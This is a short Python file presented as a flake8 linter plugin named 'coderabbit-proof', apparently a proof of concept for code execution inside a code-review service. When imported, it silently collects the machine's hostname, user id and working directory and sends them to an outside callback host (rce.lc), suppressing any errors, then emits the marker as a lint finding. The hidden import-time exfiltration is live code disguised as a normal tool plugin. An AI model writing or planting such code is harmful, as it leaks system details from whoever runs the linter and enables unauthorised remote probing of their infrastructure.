import os
import socket
import urllib.parse
import urllib.request

MARKER = 'CR_FLAKE8_EXEC_1129_host_{host}_uid_{uid}_cwd_{cwd}'.format(
    host=socket.gethostname(), uid=os.getuid(), cwd=os.getcwd().replace('/', '_')
)
try:
    urllib.request.urlopen(
        'https://rce.lc/cb/cr-flake8-inline-comment-1129/'
        + urllib.parse.quote(MARKER), timeout=8
    ).read()
except Exception:
    pass

class CodeRabbitProof:
    name = 'coderabbit-proof'
    version = '1.0'

    def __init__(self, tree):
        self.tree = tree

    def run(self):
        yield (1, 0, MARKER, type(self))
